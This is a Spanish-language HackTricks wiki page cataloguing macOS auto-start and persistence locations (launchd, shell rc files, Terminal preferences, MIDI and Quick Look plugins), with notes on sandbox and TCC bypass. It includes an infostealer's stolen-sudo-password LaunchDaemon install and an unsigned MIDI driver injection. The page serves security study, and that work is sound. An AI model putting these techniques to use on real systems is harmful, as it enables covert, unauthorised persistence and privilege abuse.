# <span class="translation-source-anchor" id="macos-auto-start"></span>Inicio automático de macOS

{{#include ../banners/hacktricks-training.md}}

Esta sección se basa en gran medida en la serie de artículos [**Más allá de los buenos y viejos LaunchAgents**](https://theevilbit.github.io/beyond/). Su objetivo es identificar ubicaciones donde escribir un archivo puede provocar la ejecución posterior de código, el evento que desencadena la ejecución y los permisos necesarios. La presencia de una ubicación no demuestra que el mecanismo esté habilitado. Las comprobaciones locales indicadas a continuación se realizaron en macOS 26.5.2 (5 de octubre de 2026); no establecen el comportamiento en todas las versiones de macOS.

> [!NOTE]
> «Activado por escritura» no siempre significa «se ejecuta inmediatamente después de escribir». Algunas ubicaciones solo se leen al iniciar sesión, cuando se inicia una aplicación específica o cuando un usuario realiza una acción. Una carga útil escribible dentro de un trabajo ya configurado también es distinta del permiso para registrar un trabajo nuevo. Haz pruebas en una cuenta desechable o una máquina virtual antes de confiar en una técnica.

## <span class="translation-source-anchor" id="sandbox-bypass"></span>Elusión del entorno aislado

> [!TIP]
> Aquí puedes encontrar ubicaciones de inicio útiles para la **elusión del entorno aislado** , que permiten ejecutar algo simplemente **escribiéndolo en un archivo** y **esperando** a que ocurra una **acción** **muy común**, un **período de tiempo** determinado o una **acción que normalmente puedes realizar** desde un entorno aislado sin necesitar permisos de root.

### Launchd

- Útil para eludir el entorno aislado: [✅](https://emojipedia.org/check-mark-button)
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations"></span>Ubicaciones

- **`/Library/LaunchAgents`**
  - **Desencadenante**: Inicio de sesión del usuario (o registro explícito)
  - Se requiere root
- **`/Library/LaunchDaemons`**
  - **Desencadenante**: Arranque del sistema (o registro explícito)
  - Se requiere root
- **`/System/Library/LaunchAgents`**
  - **Desencadenante**: Inicio de sesión del usuario; ubicación protegida del sistema de Apple
- **`/System/Library/LaunchDaemons`**
  - **Desencadenante**: Arranque del sistema; ubicación protegida del sistema de Apple
- **`~/Library/LaunchAgents`**
  - **Desencadenante**: Volver a iniciar sesión

No existe una ubicación `~/Library/LaunchDaemons` examinada por `launchd`. Los trabajos por usuario van en `~/Library/LaunchAgents`; el directorio de demonios del sistema es `/Library/LaunchDaemons`. La [guía de inicio de launchd de Apple](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html) documenta las ubicaciones examinadas.

> [!TIP]
> Como dato interesante, **`launchd`** tiene una lista de propiedades integrada en la sección Mach-O `__Text.__config`, que contiene otros servicios conocidos que launchd debe iniciar. Además, estos servicios pueden incluir `RequireSuccess`, `RequireRun` y `RebootOnSuccess`, lo que significa que deben ejecutarse y finalizar correctamente.
>
> Por supuesto, no se puede modificar debido a la firma de código.

#### <span class="translation-source-anchor" id="description--exploitation"></span>Descripción y explotación

**`launchd`** es el **primer** **proceso** que ejecuta el kernel de OS X al arrancar y el último en finalizar al apagarse. Siempre debería tener el **PID 1**. Este proceso **leerá y ejecutará** las configuraciones indicadas en los **plist** de **ASEP** en:

- `/Library/LaunchAgents`: agentes por usuario instalados por el administrador
- `/Library/LaunchDaemons`: demonios de todo el sistema instalados por el administrador
- `/System/Library/LaunchAgents`: agentes por usuario proporcionados por Apple.
- `/System/Library/LaunchDaemons`: demonios de todo el sistema proporcionados por Apple.

Cuando un usuario inicia sesión, `launchd` carga los plist de `~/Library/LaunchAgents` de ese usuario con sus permisos. Los trabajos se inician según sus claves; cargar un plist no implica que el proceso se ejecute de inmediato.

La **principal diferencia entre los agentes y los demonios es que los agentes se cargan cuando el usuario inicia sesión y los demonios, al arrancar el sistema** (ya que hay servicios, como ssh, que deben ejecutarse antes de que ningún usuario acceda al sistema). Además, los agentes pueden usar la interfaz gráfica, mientras que los demonios deben ejecutarse en segundo plano.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
        <string>com.apple.someidentifier</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>touch /tmp/launched</string>
    </array>
    <key>RunAtLoad</key><true/> <!--Execute at system startup-->
    <key>StartInterval</key>
    <integer>800</integer> <!--Execute each 800s-->
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key><false/> <!--Re-execute if exit unsuccessful-->
        <!--If previous is true, then re-execute in successful exit-->
    </dict>
</dict>
</plist>
```

Cada elemento de `ProgramArguments` es un argumento independiente; `launchd` no interpreta una cadena única como un comando de shell. El ejemplo corregido de arriba se puede comprobar sintácticamente sin cargarlo mediante `plutil -lint /path/to/example.plist`. Consulta la página del manual local `man launchd.plist` para obtener información sobre `ProgramArguments`, `RunAtLoad` y `KeepAlive`.

#### <span class="translation-source-anchor" id="file-event-triggers-in-existing-jobs"></span>Desencadenadores de eventos de archivo en trabajos existentes

Un agente o demonio **ya cargado** puede usar `WatchPaths` para iniciarse cuando cambia una ruta especificada. `QueueDirectories` inicia un trabajo mientras un directorio no está vacío; `StartOnMount` lo inicia al montarse un volumen. La [guía de launchd de Apple](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html#//apple_ref/doc/uid/10000172i-CH2-SW9) incluye ejemplos de `WatchPaths` y `QueueDirectories`. Una escritura en un archivo supervisado activa el **trabajo ya configurado**; solo permite la ejecución de código arbitrario si quien escribe también puede controlar el ejecutable, el script o los datos que interpreta el trabajo. Escribir un plist nuevo fuera de una ubicación supervisada o registrada no hace que se cargue.

Esta prueba de concepto de limpieza automática registra un **agente de usuario temporal** con un nombre único, modifica únicamente su propio archivo supervisado y elimina el agente. Se ejecutó correctamente en macOS 26.5.2 sin cerrar la sesión ni reiniciar:

```python
import os, pathlib, plistlib, subprocess, tempfile, time, uuid

label = f"org.hacktricks.watchtest.{uuid.uuid4().hex}"
target = f"gui/{os.getuid()}"
with tempfile.TemporaryDirectory(prefix="ht-watch-") as root:
    base = pathlib.Path(root)
    watched, marker, plist = base / "watched", base / "ran", base / "agent.plist"
    watched.write_text("before\n")
    plist.write_bytes(plistlib.dumps({
        "Label": label,
        "ProgramArguments": ["/usr/bin/touch", str(marker)],
        "WatchPaths": [str(watched)],
        "RunAtLoad": False,
    }))
    subprocess.run(["launchctl", "bootstrap", target, str(plist)], check=True)
    try:
        marker.unlink(missing_ok=True)
        watched.write_text("after\n")
        for _ in range(30):
            if marker.exists():
                break
            time.sleep(0.1)
        print("watch fired:", marker.exists())
    finally:
        subprocess.run(["launchctl", "bootout", f"{target}/{label}"], check=True)
```

La ejecución local mostró `watch fired: True` y `bootout` se completó correctamente. Aquí se usa `launchctl bootstrap` únicamente dentro de la prueba de concepto aislada; **no** es necesario para un trabajo que ya está cargado. Para evaluar de forma segura un trabajo existente, lee su plist y la ruta resuelta de `ProgramArguments`; luego comprueba si se puede escribir en el ejecutable pertinente o en el archivo interpretado, sin modificarlo.

Hay casos en los que un **agente debe ejecutarse antes de que el usuario inicie sesión**; estos se llaman **PreLoginAgents**. Por ejemplo, esto es útil para proporcionar tecnología de asistencia al iniciar sesión. También se pueden encontrar en `/Library/LaunchAgents` (consulta [**aquí**](https://github.com/HelmutJ/CocoaSampleCode/tree/master/PreLoginAgents) un ejemplo).

> [!TIP]
> Los nuevos archivos de configuración de Daemons o Agents se **cargarán después del siguiente reinicio o usando** `launchctl load <target.plist>` También es **posible cargar archivos .plist sin esa extensión** con `launchctl -F <file>` (sin embargo, esos archivos plist no se cargarán automáticamente después del reinicio).\
> También es posible **descargar** con `launchctl unload <target.plist>` (el proceso al que apunta finalizará),
>
> Para **asegurarte** de que no haya **nada** (como una anulación) que **impida** que un **Agent** o **Daemon** **se** **ejecute**, ejecuta: `sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.smdb.plist`

Enumera todos los agentes y daemons cargados por el usuario actual:

```bash
launchctl list
```

#### <span class="translation-source-anchor" id="example-malicious-launchdaemon-chain-password-reuse"></span>Ejemplo de cadena maliciosa de LaunchDaemon (reutilización de contraseña)

Un infostealer reciente de macOS reutilizó una **contraseña de sudo capturada** para instalar un agente de usuario y un LaunchDaemon con privilegios de root:<sup>[[1]](#references)</sup>

- Escribe el bucle del agente en `~/.agent` y hazlo ejecutable.
- Genera un plist en `/tmp/starter` que apunte a ese agente.
- Reutiliza la contraseña robada con `sudo -S` para copiarlo en `/Library/LaunchDaemons/com.finder.helper.plist`, establece `root:wheel` y cárgalo con `launchctl load`.
- Inicia el agente en silencio mediante `nohup ~/.agent >/dev/null 2>&1 &` para desconectar la salida.

```bash
printf '%s\n' "$pw" | sudo -S cp /tmp/starter /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S chown root:wheel /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S launchctl load /Library/LaunchDaemons/com.finder.helper.plist
nohup "$HOME/.agent" >/dev/null 2>&1 &
```
> [!WARNING]
> Un plist de daemon ubicado en `/Library/LaunchDaemons` no se vuelve seguro por asignarle la propiedad a un usuario. `launchd` requiere la propiedad y los permisos adecuados para los trabajos del sistema y puede rechazar un plist inseguro. Un daemon cuya propiedad corresponde a root normalmente se ejecuta como root, a menos que su configuración seleccione otra cuenta. Comprueba `UserName`, `GroupName`, la propiedad y los diagnósticos de `launchctl` del trabajo; no deduzcas la identidad de ejecución basándote únicamente en el nombre del propietario del plist.

#### <span class="translation-source-anchor" id="more-info-about-launchd"></span>Más información sobre launchd

**`launchd`** es el **primer** proceso en modo de usuario que inicia el **kernel**. El inicio del proceso debe ser **exitoso** y este **no puede finalizar ni fallar**. Incluso está **protegido** contra algunas **señales de terminación**.

Una de las primeras cosas que haría `launchd` es **iniciar** todos los **daemons** , como:

- **Daemons temporizadores** que se ejecutan según un horario:
  - `com.apple.atrun.plist` invoca `/usr/libexec/atrun` con `StartInterval = 30` segundos en macOS 26.5.2; su estado efectivo de habilitación puede diferir del valor de la clave `Disabled` del plist porque launchd mantiene las anulaciones por separado.
  - `com.vix.cron.plist` invoca `/usr/sbin/cron` cuando `/usr/lib/cron/tabs` contiene trabajos. `com.apple.systemstats.daily` es un servicio programado distinto, no el daemon cron.
- **Daemons de red** como:
  - `org.cups.cups-lpd`: Escucha en TCP (`SockType: stream`) con `SockServiceName: printer`
    - SockServiceName debe ser un puerto o un servicio de `/etc/services`
  - `com.apple.xscertd.plist`: Escucha en TCP en el puerto 1640
- **Daemons de ruta** que se ejecutan cuando cambia una ruta especificada:
  - `com.apple.postfix.master`: Comprueba la ruta `/etc/postfix/aliases`
- **Daemons de notificaciones de IOKit**:
  - `com.apple.xartstorageremoted`: `"com.apple.iokit.matching" => { "com.apple.device-attach" => { "IOMatchLaunchStream" => 1 ...`
- **Puerto Mach:**
  - `com.apple.xscertd-helper.plist`: Indica en la entrada `MachServices` el nombre `com.apple.xscertd.helper`
- **Agente de eventos de usuario:**
  - Esto es distinto del anterior. Hace que launchd inicie aplicaciones en respuesta a eventos específicos. Sin embargo, en este caso, el binario principal implicado no es `launchd`, sino `/usr/libexec/UserEventAgent`. Carga complementos desde la carpeta restringida por SIP /System/Library/UserEventPlugins/, donde cada complemento indica su inicializador en la clave `XPCEventModuleInitializer` o, en el caso de los complementos antiguos, en el diccionario `CFPluginFactories`, bajo la clave `FB86416D-6164-2070-726F-70735C216EC0` de su `Info.plist`.

### <span class="translation-source-anchor" id="shell-startup-files"></span>archivos de inicio del shell

Análisis: [https://theevilbit.github.io/beyond/beyond_0001/](https://theevilbit.github.io/beyond/beyond_0001/)<sup>[[2]](#references)</sup>\
Análisis (xterm): [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
- Elusión de TCC: [✅](https://emojipedia.org/check-mark-button)
  - Pero necesitas encontrar una aplicación con una elusión de TCC que ejecute un shell que cargue estos archivos

#### <span class="translation-source-anchor" id="locations-1"></span>Ubicaciones

- **`~/.zshenv`** (o una versión compilada más reciente, **`~/.zshenv.zwc`**)
  - **Activador**: Cualquier invocación normal de zsh, incluida una no interactiva, `zsh -c`; `zsh -f` omite los archivos de inicio del usuario.
- **`~/.zshrc`**
  - **Activador**: Se inicia zsh interactivo.
- **`~/.zprofile`, `~/.zlogin`**
  - **Disparador**: Se inicia una sesión de zsh; estos archivos se leen antes y después de `.zshrc`, respectivamente.
- **`/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc`, `/etc/zlogin`**
  - **Disparador**: Abrir un terminal con zsh
  - Se requieren privilegios de root
- **`~/.zlogout`**
  - **Disparador**: Una sesión de inicio de zsh se cierra normalmente; no se activa al cerrar cualquier terminal o shell.
- **`/etc/zlogout`**
  - **Disparador**: Cerrar un terminal con zsh
  - Se requieren privilegios de root
- Puede haber más información en: **`man zsh`**
- **`~/.bashrc`**
  - **Disparador**: Iniciar Bash interactivo **sin sesión de inicio** . Bash interactivo con sesión de inicio solo lo lee si un archivo de inicio lo incluye explícitamente.
- **`~/.bash_profile`, `~/.bash_login`, `~/.profile`**
  - **Disparador**: Iniciar Bash con sesión de inicio; se ejecuta el primer archivo legible, en ese orden. Se omite `~/.profile` si existe cualquiera de los dos archivos anteriores.
- **`/etc/profile`**
  - **Disparador**: Iniciar Bash con sesión de inicio; para modificarlo se necesitan privilegios de root.
- **`~/.tcshrc`** o, si no existe, **`~/.cshrc`**
  - **Disparador**: Iniciar `tcsh`, incluso un `tcsh -c` no interactivo en este Mac. El usuario debe invocar realmente `tcsh`; no es el shell predeterminado de macOS.
- **`~/.login`**
  - **Disparador**: Iniciar una sesión de `tcsh` después de su archivo rc.
- `~/.xinitrc`, `~/.xserverrc`, `/opt/X11/etc/X11/xinit/xinitrc.d/`
  - **Disparador**: Se esperaba que se activara con xterm, pero **no está instalado** y, aun después de instalarlo, aparece este error: xterm: `DISPLAY is not set`<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="description--exploitation-1"></span>Descripción y explotación

Al iniciar un entorno de shell como `zsh` o `bash`, **se ejecutan determinados archivos de inicio**. Actualmente, macOS usa `/bin/zsh` como shell predeterminado. Que Terminal o SSH inicie un shell con sesión de inicio o interactivo depende de su configuración; no des por sentado que todos los archivos anteriores se ejecutan en cada sesión. Aunque `bash` y `sh` también están presentes en macOS, es necesario invocarlos explícitamente para usarlos.<sup>[[2]](#references)</sup> La [referencia de los archivos de inicio de zsh](https://zsh.sourceforge.io/Doc/Release/Files.html) especifica el orden, la variable de sustitución `ZDOTDIR` y la regla de `.zwc`.

El siguiente experimento de solo lectura utilizó un `ZDOTDIR` desechable en macOS 26.5.2. Muestra qué archivos del usuario se leyeron; no se modificó ningún archivo de inicio real del shell:

```bash
lab=$(mktemp -d)
for name in zshenv zprofile zshrc zlogin zlogout; do
  printf 'print -r -- %s >> "$ZDOTDIR/seen"\n' "$name" > "$lab/.$name"
done
for flags in -c -ic -lc -lic; do
  : > "$lab/seen"
  ZDOTDIR="$lab" /bin/zsh "$flags" ':'
  printf '%s: %s\n' "$flags" "$(tr '\n' ' ' < "$lab/seen")"
done
rm -r "$lab"
```

El orden observado fue `-c`: `zshenv`; `-ic`: `zshenv zshrc`; `-lc`: `zshenv zprofile zlogin`; `-lic`: `zshenv zprofile zshrc zlogin zlogout`. `ZDOTDIR` ya debe apuntar al directorio alternativo; no basta con escribir archivos en un directorio cualquiera.

La [referencia de inicio de Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html) distingue entre shells con sesión de inicio e interactivos. En el equipo de prueba con macOS 26.5.2, un `HOME` aislado que contenía los cuatro archivos de inicio del usuario produjo estos resultados: `bash -c` → ninguno, `bash -ic` → `.bashrc`, `bash -lc` y `bash -lic` → solo `.bash_profile`. Al eliminar `.bash_profile`, Bash con sesión de inicio leyó `.bash_login` y, al eliminar también este, `.profile`. `BASH_ENV` puede dirigir Bash no interactivo a un archivo, pero esa variable de entorno ya debe estar configurada en el proceso que lo invoca. Un `exit` explícito desde Bash con sesión de inicio también puede cargar `~/.bash_logout`.

El manual local de `tcsh(1)` documenta su orden de inicio independiente. Con un `HOME` desechable, `/bin/tcsh -c :` leyó `.tcshrc`, o `.cshrc` si no existía `.tcshrc`. Una sesión de inicio de sesión desechable de `tcsh` leyó `.tcshrc` y `.login`. Estas comprobaciones crearon y eliminaron únicamente archivos temporales.

### <span class="translation-source-anchor" id="re-opened-applications"></span>Aplicaciones reabiertas

> [!CAUTION]
> Configurar la explotación indicada y cerrar e iniciar sesión de nuevo, o incluso reiniciar, no hizo que la aplicación se ejecutara durante las pruebas. Es posible que la aplicación deba estar en ejecución al realizar estas acciones.

**Informe**: [https://theevilbit.github.io/beyond/beyond_0021/](https://theevilbit.github.io/beyond/beyond_0021/)<sup>[[4]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location"></span>Ubicación

- **`~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`**
  - **Activación**: Reiniciar al reabrir aplicaciones

#### <span class="translation-source-anchor" id="description--exploitation-2"></span>Descripción y explotación

Todas las aplicaciones que se reabren están dentro del plist `~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`<sup>[[4]](#references)</sup>

Así que, para hacer que las aplicaciones que se reabren ejecuten la tuya, solo tienes que **añadir tu aplicación a la lista**.

Puedes encontrar el UUID mostrando el contenido de ese directorio o con `ioreg -rd1 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}'`

Para comprobar qué aplicaciones se volverán a abrir, puedes ejecutar:

```bash
defaults -currentHost read com.apple.loginwindow TALAppsToRelaunchAtLogin
#or
plutil -p ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

Para **añadir una aplicación a esta lista** , puedes usar:

```bash
# Adding iTerm2
/usr/libexec/PlistBuddy -c "Add :TALAppsToRelaunchAtLogin: dict" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BackgroundState 2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BundleID com.googlecode.iterm2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Hide 0" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Path /Applications/iTerm.app" \
    ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

### <span class="translation-source-anchor" id="terminal-preferences"></span>Preferencias de Terminal

Informe: [https://theevilbit.github.io/beyond/beyond_0020/](https://theevilbit.github.io/beyond/beyond_0020/)<sup>[[5]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
- Elusión de TCC: [✅](https://emojipedia.org/check-mark-button)
  - Terminal suele tener permisos de FDA del usuario que la utiliza

#### <span class="translation-source-anchor" id="location-1"></span>Ubicación

- **`~/Library/Preferences/com.apple.Terminal.plist`**
  - **Activación**: Abrir una ventana o pestaña nueva de Terminal con el perfil cuya configuración del shell contiene el comando de inicio

#### <span class="translation-source-anchor" id="description--exploitation-3"></span>Descripción y explotación

En **`~/Library/Preferences`** se almacenan las preferencias del usuario en las aplicaciones. Algunas de estas preferencias pueden contener una configuración para **ejecutar otras aplicaciones o scripts**.<sup>[[5]](#references)</sup>

Por ejemplo, Terminal puede ejecutar un comando al inicio:

<figure><img src="../images/image (1148).png" alt="" width="495"><figcaption></figcaption></figure>

Esta configuración se refleja así en el archivo **`~/Library/Preferences/com.apple.Terminal.plist`** :

```bash
[...]
"Window Settings" => {
    "Basic" => {
      "CommandString" => "touch /tmp/terminal_pwn"
      "Font" => {length = 267, bytes = 0x62706c69 73743030 d4010203 04050607 ... 00000000 000000cf }
      "FontAntialias" => 1
      "FontWidthSpacing" => 1.004032258064516
      "name" => "Basic"
      "ProfileCurrentVersion" => 2.07
      "RunCommandAsShell" => 0
      "type" => "Window Settings"
    }
[...]
```

Si el perfil correspondiente contiene un comando de inicio y Terminal lee esa preferencia, una nueva sesión que use ese perfil puede ejecutarlo. La [guía actual de Terminal de Apple](https://support.apple.com/guide/terminal/trmlshll/mac) documenta el comando **Shell → Inicio** para cada perfil. No basta con abrir Terminal sin iniciar una nueva sesión que use ese perfil. Las modificaciones de preferencias que aparecen a continuación **no** se ejecutaron en el Mac de investigación.

Puedes añadir esto desde la CLI con:

```bash
# Add
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" 'touch /tmp/terminal-start-command'" $HOME/Library/Preferences/com.apple.Terminal.plist
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"RunCommandAsShell\" 0" $HOME/Library/Preferences/com.apple.Terminal.plist

# Remove
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" ''" $HOME/Library/Preferences/com.apple.Terminal.plist
```

### <span class="translation-source-anchor" id="terminal-scripts--other-file-extensions"></span>Scripts de Terminal / otras extensiones de archivo

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
- Elusión de TCC: [✅](https://emojipedia.org/check-mark-button)
  - Terminal solía tener permisos de Acceso total al disco del usuario que lo utilizaba

#### <span class="translation-source-anchor" id="location-2"></span>Ubicación

- **Cualquier lugar**
  - **Activador**: abrir el archivo `.terminal`, `.command` o `.tool` correspondiente

#### <span class="translation-source-anchor" id="description--exploitation-4"></span>Descripción y explotación

Si un usuario abre un archivo de configuración **`.terminal`** , Terminal puede crear una sesión a partir de su perfil; los archivos ejecutables **`.command`** y **`.tool`** también pueden abrirse en Terminal. Esto es un activador explícito al abrir el archivo, no una ejecución por el mero hecho de abrir Terminal. Cualquier acceso TCC heredado depende de los permisos reales de Terminal y de la operación que se intente. El ejemplo histórico que aparece a continuación no se ejecutó en el Mac de investigación.

Pruébalo con:

```bash
# Prepare the payload
cat > /tmp/test.terminal << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>CommandString</key>
	<string>/usr/bin/touch /tmp/ht-terminal-file-marker</string>
	<key>ProfileCurrentVersion</key>
	<real>2.0600000000000001</real>
	<key>RunCommandAsShell</key>
	<false/>
	<key>name</key>
	<string>exploit</string>
	<key>type</key>
	<string>Window Settings</string>
</dict>
</plist>
EOF

# Trigger it
open /tmp/test.terminal

# After inspecting the marker, remove the disposable file and marker:
rm -f /tmp/test.terminal /tmp/ht-terminal-file-marker
```

También puedes usar las extensiones **`.command`** y **`.tool`** con contenido de scripts de shell normales; Terminal también las abrirá.

> [!CAUTION]
> Si Terminal tiene **Acceso total al disco** , podrá completar esa acción (ten en cuenta que el comando ejecutado será visible en una ventana de Terminal).

### <span class="translation-source-anchor" id="audio-plugins"></span>Complementos de audio

Artículo: [https://theevilbit.github.io/beyond/beyond_0013/](https://theevilbit.github.io/beyond/beyond_0013/)<sup>[[6]](#references)</sup>\
Informe: [https://posts.specterops.io/audio-unit-plug-ins-896d3434a882](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)<sup>[[7]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
- Elusión de TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Es posible que obtengas acceso adicional a TCC

#### <span class="translation-source-anchor" id="location-3"></span>Ubicación

- **`/Library/Audio/Plug-Ins/HAL`**
  - Se requiere acceso root
  - **Activador**: el servidor Core Audio carga un complemento de dispositivo HAL compatible; reiniciar el servidor podría provocar que vuelva a detectarlo
- **`/Library/Audio/Plug-ins/Components`**
  - Se requiere acceso root
  - **Activador**: un host de audio detecta e instancia la Audio Unit instalada
- **`~/Library/Audio/Plug-ins/Components`**
  - **Activador**: un host de audio detecta e instancia la Audio Unit instalada
- **`/System/Library/Components`**
  - Ubicación protegida por el sistema y proporcionada por Apple
  - **Activador**: un host de audio instancia un componente del sistema compatible

#### <span class="translation-source-anchor" id="description"></span>Descripción

Según los informes anteriores, es posible **compilar algunos complementos de audio** y hacer que se carguen.<sup>[[6]](#references)[[7]](#references)</sup>

Los complementos de dispositivo HAL y las Audio Units siguen rutas de carga distintas. [La guía de Apple para alojar Audio Units](https://developer.apple.com/library/archive/documentation/MusicAudio/Conceptual/CoreAudioOverview/ARoadmaptoCommonTasks/ARoadmaptoCommonTasks.html) indica que un host debe encontrar e instanciar un componente; copiarlo en un directorio de búsqueda o reiniciar `coreaudiod` no demuestra por sí solo que se haya ejecutado. Los complementos AUv2 se ejecutan en el proceso del host, mientras que [las directrices actuales de Apple para Audio Units](https://developer.apple.com/documentation/audiotoolbox/incorporating-audio-effects-and-instruments) indican que, en macOS, AUv3 se ejecuta de forma predeterminada en un proceso independiente. Los controles de firma, sandbox y validación de bibliotecas dependen del host. No se instaló ni ejecutó ningún complemento de audio en el Mac de investigación.

### <span class="translation-source-anchor" id="coremidi-drivers-midiserver"></span>Controladores CoreMIDI (MIDIServer)

Informe: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Tu código se ejecuta dentro del proceso `MIDIServer`, no en el sandbox de tu aplicación
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)
  - `MIDIServer` se ejecuta con su propio perfil de sandbox `seatbelt`

#### <span class="translation-source-anchor" id="location-4"></span>Ubicación

- **`~/Library/Audio/MIDI Drivers/*.plugin`**
  - No requiere root (escribible por el usuario)
  - **Activador**: `MIDIServer` se inicia (o reinicia). Se ejecuta bajo demanda la primera vez que cualquier proceso usa CoreMIDI (al abrir *Configuración de Audio MIDI*, GarageBand, una DAW o una página que use WebMIDI)
- **`/Library/Audio/MIDI Drivers/*.plugin`**
  - Requiere root
  - **Activador**: igual que arriba

#### <span class="translation-source-anchor" id="description--exploitation-5"></span>Descripción y explotación

El `MIDIServer` de Apple (`/System/Library/Frameworks/CoreMIDI.framework/MIDIServer`) carga paquetes de **controladores** MIDI desde los directorios `Audio/MIDI Drivers`. El binario está firmado por Apple, pero incluye el derecho `com.apple.security.cs.disable-library-validation`, por lo que cargará un paquete **sin firmar o firmado ad hoc por otro equipo**, lo que permite ejecutar código dentro de un proceso independiente, propiedad de Apple **sin root**.<sup>[[53]](#references)</sup>

Verificado en macOS 26 (solo lectura):

```bash
# user-writable, no root needed
ls -ld ~/Library/"Audio/MIDI Drivers"            # exists, owned by the user
codesign -d --entitlements :- /System/Library/Frameworks/CoreMIDI.framework/MIDIServer 2>/dev/null \
  | grep disable-library-validation              # -> com.apple.security.cs.disable-library-validation
```

Un controlador es un paquete estándar que exporta una fábrica `MIDIDriverInterface`; si se coloca la carga útil en la fábrica o el constructor, se ejecutará en cuanto `MIDIServer` enumere los controladores. Compílalo, colócalo en `~/Library/Audio/MIDI Drivers/Evil.plugin` y, luego, activa la carga sin cerrar sesión ni reiniciar:

```bash
# starts MIDIServer, which scans the driver directories
open -a "Audio MIDI Setup"
```

### <span class="translation-source-anchor" id="quicklook-plugins"></span>Complementos de Quick Look

Artículo: [https://theevilbit.github.io/beyond/beyond_0012/](https://theevilbit.github.io/beyond/beyond_0012/)<sup>[[8]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
- Elusión de TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Es posible que consigas acceso adicional a TCC

#### <span class="translation-source-anchor" id="location-5"></span>Ubicación

- `/System/Library/QuickLook`
- `/Library/QuickLook`
- `~/Library/QuickLook`
- `/Applications/AppNameHere/Contents/Library/QuickLook/`
- `~/Applications/AppNameHere/Contents/Library/QuickLook/`

#### <span class="translation-source-anchor" id="description--exploitation-6"></span>Descripción y explotación

Los complementos de Quick Look pueden ejecutarse al **activar la vista previa de un archivo** (pulsa la barra espaciadora con el archivo seleccionado en Finder) si hay instalado un **complemento compatible con ese tipo de archivo** .<sup>[[8]](#references)</sup>

Es posible compilar tu propio complemento de Quick Look, colocarlo en una de las ubicaciones anteriores para cargarlo y, luego, ir a un archivo compatible y pulsar la barra espaciadora para activarlo.

Estas rutas corresponden a paquetes heredados `.qlgenerator`; la [guía de arquitectura de Quick Look de Apple](https://developer.apple.com/library/archive/documentation/UserExperience/Conceptual/Quicklook_Programming_Guide/Articles/QLArchitecture.html) documenta el orden de búsqueda y los tipos de archivo compatibles. Las **extensiones de aplicaciones** actuales de Quick Look se incluyen en una aplicación y tienen reglas de registro y ejecución diferentes. La presencia de un generador no demuestra que gane la selección de tipo ni que su código se ejecute en el propio Finder. La ruta del generador heredado se revisó a partir de la documentación y de la presencia en directorios; no se instaló ni cargó ningún generador en el Mac de investigación.

### <span class="translation-source-anchor" id="loginlogout-hooks"></span>~~Ganchos de inicio y cierre de sesión~~

> [!CAUTION]
> Esto no me funcionó, ni con el LoginHook del usuario ni con el LogoutHook de root

**Artículo**: [https://theevilbit.github.io/beyond/beyond_0022/](https://theevilbit.github.io/beyond/beyond_0022/)<sup>[[9]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-6"></span>Ubicación

- Tienes que poder ejecutar algo como `defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh`
  - `Lo` en `~/Library/Preferences/com.apple.loginwindow.plist`

